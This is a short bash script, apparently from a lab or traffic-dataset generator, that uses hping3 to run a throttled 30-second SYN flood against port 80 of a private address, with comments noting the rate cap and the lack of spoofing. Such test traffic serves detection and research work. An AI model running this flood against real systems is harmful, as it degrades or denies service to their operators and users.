#!/bin/bash
# 2015-era: SYN flood against the web port, capped at ~500 packets/s for 30 s (benign intensity).
# The attacker's real source address is kept (no spoofing), so every flow is attributable.
timeout 30 hping3 -S -p 80 -i u2000 172.30.0.10 >/dev/null 2>&1
true
